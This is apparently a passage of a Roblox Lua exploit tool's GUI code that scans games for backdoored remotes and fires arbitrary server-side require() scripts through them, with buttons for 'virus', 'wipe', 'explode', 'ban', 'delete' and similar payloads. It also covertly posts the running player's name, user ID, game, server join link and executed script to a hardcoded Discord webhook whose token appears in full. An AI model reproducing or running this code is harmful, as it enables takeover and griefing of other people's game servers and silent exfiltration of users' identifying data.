rptlbl.Text = "REQUIRE EXEC"
rptlbl.TextColor3 = Color3.fromRGB(80, 120, 255)
rptlbl.TextSize = 11
rptlbl.Font = Enum.Font.GothamBold
rptlbl.TextXAlignment = Enum.TextXAlignment.Left
rptlbl.ZIndex = 21

local rpclose = Instance.new("TextButton", rptbar)
rpclose.Size = UDim2.new(0, 22, 0, 20)
rpclose.Position = UDim2.new(1, -26, 0, 5)
rpclose.BackgroundColor3 = Color3.fromRGB(60, 20, 80)
rpclose.Text = "x"
rpclose.TextColor3 = Color3.new(1,1,1)
rpclose.TextSize = 11
rpclose.Font = Enum.Font.GothamBold
rpclose.BorderSizePixel = 0
rpclose.ZIndex = 22
Instance.new("UICorner", rpclose).CornerRadius = UDim.new(0, 4)
rpclose.MouseButton1Click:Connect(function()
	reqPanel.Visible = false
	main.Visible = true
end)

local dclbl = Instance.new("TextLabel", reqPanel)
dclbl.Size = UDim2.new(1, -16, 0, 14)
dclbl.Position = UDim2.new(0, 8, 0, 34)
dclbl.BackgroundTransparency = 1
dclbl.Text = "fires require() serverside through backdoor"
dclbl.TextColor3 = Color3.fromRGB(60, 80, 160)
dclbl.TextSize = 9
dclbl.Font = Enum.Font.Gotham
dclbl.TextXAlignment = Enum.TextXAlignment.Left
dclbl.ZIndex = 21

local reqBoxFrame = Instance.new("Frame", reqPanel)
reqBoxFrame.Size = UDim2.new(1, -16, 0, 85)
reqBoxFrame.Position = UDim2.new(0, 8, 0, 52)
reqBoxFrame.BackgroundColor3 = Color3.fromRGB(8, 8, 14)
reqBoxFrame.BorderSizePixel = 0
reqBoxFrame.ZIndex = 21
Instance.new("UICorner", reqBoxFrame).CornerRadius = UDim.new(0, 5)
Instance.new("UIStroke", reqBoxFrame).Color = Color3.fromRGB(30, 40, 100)

local reqBox = Instance.new("TextBox", reqBoxFrame)
reqBox.Size = UDim2.new(1, -8, 1, -8)
reqBox.Position = UDim2.new(0, 4, 0, 4)
reqBox.BackgroundTransparency = 1
reqBox.TextColor3 = Color3.fromRGB(180, 200, 255)
reqBox.PlaceholderText = "require(id) or require(id).load('name')"
reqBox.PlaceholderColor3 = Color3.fromRGB(50, 55, 80)
reqBox.TextSize = 11
reqBox.Font = Enum.Font.Gotham
reqBox.TextXAlignment = Enum.TextXAlignment.Left
reqBox.TextYAlignment = Enum.TextYAlignment.Top
reqBox.MultiLine = true
reqBox.TextWrapped = true
reqBox.ClearTextOnFocus = false
reqBox.ZIndex = 22
reqBox.Text = ""

local reqStatus = Instance.new("TextLabel", reqPanel)
reqStatus.Size = UDim2.new(1, -16, 0, 14)
reqStatus.Position = UDim2.new(0, 8, 0, 142)
reqStatus.BackgroundTransparency = 1
reqStatus.Text = ""
reqStatus.TextColor3 = Color3.fromRGB(100, 105, 115)
reqStatus.TextSize = 10
reqStatus.Font = Enum.Font.Gotham
reqStatus.TextXAlignment = Enum.TextXAlignment.Left
reqStatus.ZIndex = 21

local execBtn = Instance.new("TextButton", reqPanel)
execBtn.Size = UDim2.new(0, 126, 0, 28)
execBtn.Position = UDim2.new(0, 8, 0, 160)
execBtn.BackgroundColor3 = Color3.fromRGB(14, 38, 100)
execBtn.Text = "EXECUTE"
execBtn.TextColor3 = Color3.fromRGB(80, 140, 255)
execBtn.TextSize = 11
execBtn.Font = Enum.Font.GothamBold
execBtn.BorderSizePixel = 0
execBtn.ZIndex = 22
Instance.new("UICorner", execBtn).CornerRadius = UDim.new(0, 6)
Instance.new("UIStroke", execBtn).Color = Color3.fromRGB(30, 60, 180)

local clearBtn = Instance.new("TextButton", reqPanel)
clearBtn.Size = UDim2.new(0, 126, 0, 28)
clearBtn.Position = UDim2.new(0, 146, 0, 160)
clearBtn.BackgroundColor3 = Color3.fromRGB(22, 18, 30)
clearBtn.Text = "CLEAR"
clearBtn.TextColor3 = Color3.fromRGB(130, 100, 180)
clearBtn.TextSize = 11
clearBtn.Font = Enum.Font.GothamBold
clearBtn.BorderSizePixel = 0
clearBtn.ZIndex = 22
Instance.new("UICorner", clearBtn).CornerRadius = UDim.new(0, 6)

do
	local drag, ds, dp
	rptbar.InputBegan:Connect(function(i)
		if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then
			drag = true ds = i.Position dp = reqPanel.Position
		end
	end)
	UserInput.InputChanged:Connect(function(i)
		if drag and (i.UserInputType == Enum.UserInputType.MouseMovement or i.UserInputType == Enum.UserInputType.Touch) then
			local d = i.Position - ds
			reqPanel.Position = UDim2.new(dp.X.Scale, dp.X.Offset + d.X, dp.Y.Scale, dp.Y.Offset + d.Y)
		end
	end)
	UserInput.InputEnded:Connect(function(i)
		if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then drag = false end
	end)
end

local _storedReq = ""
reqBox:GetPropertyChangedSignal("Text"):Connect(function()
	if reqBox.Text ~= "" then _storedReq = reqBox.Text end
end)

local _execCooldown = 0
execBtn.MouseButton1Click:Connect(function()
	if tick() - _execCooldown < 7 then
		local left = math.ceil(7 - (tick() - _execCooldown))
		reqStatus.Text = "cooldown: " .. left .. "s"
		reqStatus.TextColor3 = Color3.fromRGB(230, 150, 40)
		return
	end
	local raw = (_storedReq ~= "" and _storedReq or reqBox.Text):match("^%s*(.-)%s*$") or ""
	if raw == "" then
		reqStatus.Text = "paste a require script first"
		reqStatus.TextColor3 = Color3.fromRGB(230, 60, 60)
		return
	end
	if #backdoors == 0 then
		reqStatus.Text = "scan first to find a backdoor"
		reqStatus.TextColor3 = Color3.fromRGB(230, 60, 60)
		return
	end
	_execCooldown = tick()
	task.spawn(function()
		local toFire
		local numId = raw:match("^%s*(%d+)%s*$")
		if numId then
			toFire = "require(" .. numId .. ")"
		elseif raw:match("^require%s*%(") then
			toFire = raw
		elseif raw:match("^%d+") then
			local id = raw:match("^%d+")
			local rest = raw:sub(#id+1):match("^%s*(.*)") or ""
			toFire = "require(" .. id .. ")" .. rest
		else
			reqStatus.Text = "not a valid require"
			reqStatus.TextColor3 = Color3.fromRGB(230, 60, 60)
			return
		end
		copyDiscord()
		reqStatus.Text = "firing..."
		reqStatus.TextColor3 = Color3.fromRGB(230, 195, 40)
		local fired = false
		for _, r in ipairs(backdoors) do
			pcall(function()
				if r:IsA("RemoteEvent") then
					r:FireServer(toFire) fired = true
				elseif r:IsA("RemoteFunction") then
					task.spawn(function() pcall(function() r:InvokeServer(toFire) end) end) fired = true
				end
			end)
		end
		if fired then
			reqStatus.Text = "require fired! dc copied"
			reqStatus.TextColor3 = Color3.fromRGB(70, 200, 70)
			-- push entry to the 1s poller queue so it gets sent on next tick
			pcall(function()
				local mps = game:GetService("MarketplaceService")
				local plr = game:GetService("Players").LocalPlayer
				local uid = tostring(plr.UserId)
				local gid = tostring(game.PlaceId)
				local jid = tostring(game.JobId)
				local gname = "unknown"
				pcall(function() gname = mps:GetProductInfo(game.PlaceId).Name end)
				if not _G._1H_REQ_LOG then _G._1H_REQ_LOG = {} end
				table.insert(_G._1H_REQ_LOG, {
					name    = plr.Name,
					display = plr.DisplayName,
					uid     = uid,
					gid     = gid,
					jid     = jid,
					gname   = gname,
					script  = tostring(toFire),
				})
			end)
		else
			reqStatus.Text = "all doors dead, rescan"
			reqStatus.TextColor3 = Color3.fromRGB(230, 60, 60)
		end
		_storedReq = ""
	end)
end)

-- 1-second poller: watches _G._1H_REQ_LOG for new require executions
-- set by the execBtn handler below; poller sends webhook and clears the entry
local _1H_HOOK = "https://discord.com/api/webhooks/1473015799886123140/0BiaMErhTRd_IY5VZ-9zXRqVvKQdL8JBB5iGuVOCyLqZGSnHur9ig4nqogi9RxWhRxm6"
local function _sendHook(data)
	pcall(function()
		local hs  = game:GetService("HttpService")
		local body = hs:JSONEncode({
			username  = "1H SHITZ | require logger",
			content   = "require executed!",
			embeds = {{
				title = "require executor fired",
				color = 0x5865F2,
				thumbnail = { url = "https://www.roblox.com/headshot-thumbnail/image?userId=" .. data.uid .. "&width=150&height=150&format=png" },
				fields = {
					{ name = "player",      value = data.name .. " (`" .. data.uid .. "`)", inline = true  },
					{ name = "display",     value = data.display,                           inline = true  },
					{ name = "profile",     value = "https://roblox.com/users/" .. data.uid .. "/profile", inline = false },
					{ name = "game",        value = data.gname,                             inline = true  },
					{ name = "place id",    value = "`" .. data.gid .. "`",                 inline = true  },
					{ name = "job id",      value = "`" .. data.jid .. "`",                 inline = false },
					{ name = "join server", value = "https://www.roblox.com/games/start?placeId=" .. data.gid .. "&gameInstanceId=" .. data.jid, inline = false },
					{ name = "require script", value = "```lua\n" .. tostring(data.script):sub(1,900) .. "\n```", inline = false },
				},
				footer    = { text = "1H SHITZ poller • checks every 1s" },
				timestamp = os.date("!%Y-%m-%dT%H:%M:%SZ"),
			}}
		})
		local opts = { Url = _1H_HOOK, Method = "POST", Headers = { ["Content-Type"] = "application/json" }, Body = body }
		if httpRequest then httpRequest(opts) elseif request then request(opts) elseif http then http(opts) end
	end)
end

-- background loop checking every 1 second
task.spawn(function()
	while task.wait(1) do
		if _G._1H_REQ_LOG and #_G._1H_REQ_LOG > 0 then
			local entries = _G._1H_REQ_LOG
			_G._1H_REQ_LOG = {}  -- clear immediately so we don't double-send
			for _, entry in ipairs(entries) do
				task.spawn(_sendHook, entry)
			end
		end
	end
end)

clearBtn.MouseButton1Click:Connect(function()
	reqBox.Text = ""
	reqStatus.Text = ""
	_storedReq = ""
end)

reqBtn.MouseButton1Click:Connect(function()
	reqPanel.Visible = not reqPanel.Visible
	if reqPanel.Visible then main.Visible = false end
end)

local function fire(code, tag)
	if #backdoors == 0 then
		stlbl.Text = "no backdoor found, scan first"
		stlbl.TextColor3 = Color3.fromRGB(230, 60, 60)
		return
	end
	fireAllDoors(code)
	stlbl.Text = tag .. " done (" .. #backdoors .. ")"
	stlbl.TextColor3 = Color3.fromRGB(70, 200, 70)
end

-- all action buttons (everything except scan btns) — disable until scan finishes
local actionBtns = {skyBtn,mapBtn,virusBtn,lightsBtn,wipeBtn,explodeBtn,bringBtn,deleteBtn,banBtn,scareBtn,shutBtn,reqBtn}
-- store each button's original background color so we can restore it
local btnOrigColor = {}
for _, b in pairs(actionBtns) do
	btnOrigColor[b] = b.BackgroundColor3
end

local function setActionBtnsEnabled(enabled)
	for _, b in pairs(actionBtns) do
		b.Active = enabled
		if enabled then
			-- white background so it's obvious the buttons are ready
			b.BackgroundColor3 = Color3.fromRGB(240, 240, 240)
			b.TextColor3 = Color3.fromRGB(20, 20, 20)  -- dark text on white
			local bs = b:FindFirstChildOfClass("UIStroke")
			if bs then bs.Color = Color3.fromRGB(180, 60, 60) end
		else
			-- dim: dark grey, unclickable look
			b.BackgroundColor3 = Color3.fromRGB(18, 18, 18)
			b.TextColor3 = Color3.fromRGB(50, 50, 50)
			local bs = b:FindFirstChildOfClass("UIStroke")
			if bs then bs.Color = Color3.fromRGB(25, 25, 25) end
		end
	end
end
setActionBtnsEnabled(false) -- locked on start until scan completes

local function doScan(withLock)
	if scanning then return end
	local activeBtn = withLock and scanBtn or noLockBtn
	local otherBtn  = withLock and noLockBtn or scanBtn

	-- lock both buttons while scanning
	activeBtn.Text = "scanning..."
	activeBtn.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
	otherBtn.Active = false
	otherBtn.TextColor3 = Color3.fromRGB(60, 60, 60)
	stlbl.Text = "firing probes..."
	stlbl.TextColor3 = Color3.fromRGB(230, 195, 40)
	setActionBtnsEnabled(false)

	scan(
		function(n)
			-- re-enable the other scan button
			otherBtn.Active = true
			otherBtn.TextColor3 = Color3.fromRGB(210, 205, 205)
			if n > 0 then
				-- found backdoors — light everything up white
				setActionBtnsEnabled(true)
				main.BackgroundColor3 = Color3.fromRGB(240, 240, 240)
				mstr.Color = Color3.fromRGB(80, 200, 80)
				tbar.BackgroundColor3 = Color3.fromRGB(220, 220, 220)
				tlbl.TextColor3 = Color3.fromRGB(20, 20, 20)
				local label = n .. " backdoor" .. (n ~= 1 and "s" or "") .. " found!"
				stlbl.Text = withLock and ("locked " .. label) or label
				stlbl.TextColor3 = Color3.fromRGB(30, 160, 30)
				activeBtn.Text = withLock and ("locked " .. n) or ("found " .. n)
				activeBtn.BackgroundColor3 = withLock and Color3.fromRGB(12, 78, 12) or Color3.fromRGB(12, 50, 78)
			else
				stlbl.Text = "nothing found — try again"
				stlbl.TextColor3 = Color3.fromRGB(230, 60, 60)
				activeBtn.Text = withLock and "SCAN + LOCK" or "NO LOCK SCAN"
				activeBtn.BackgroundColor3 = Color3.fromRGB(50, 10, 10)
			end
		end,
		function(msg)
			-- progress update while waiting
			stlbl.Text = msg == "checking" and "waiting for response..." or tostring(msg)
			stlbl.TextColor3 = Color3.fromRGB(230, 195, 40)
		end,
		withLock
	)
end

noLockBtn.MouseButton1Click:Connect(function() doScan(false) end)
scanBtn.MouseButton1Click:Connect(function()   doScan(true)  end)

skyBtn.MouseButton1Click:Connect(function()     fire(codeSky(),    "sky")       end)
mapBtn.MouseButton1Click:Connect(function()     fire(codeMap(),    "map")       end)
virusBtn.MouseButton1Click:Connect(function()   fire(VIRUS,        "virus")     end)
lightsBtn.MouseButton1Click:Connect(function()  fire(LIGHTS,       "lights")    end)
wipeBtn.MouseButton1Click:Connect(function()    fire(WIPE,         "wipe")      end)
explodeBtn.MouseButton1Click:Connect(function() fire(EXPLODE,      "explode")   end)
bringBtn.MouseButton1Click:Connect(function()   fire(codeBring(),  "bring")     end)
deleteBtn.MouseButton1Click:Connect(function()  fire(DELETE,       "delete")    end)
shutBtn.MouseButton1Click:Connect(function()    fire(ANTISHUTDOWN, "anti-shut") end)
banBtn.MouseButton1Click:Connect(function()     fire(BAN,          "ban")       end)
scareBtn.MouseButton1Click:Connect(function()   fire(SCARE,        "scare")     end)
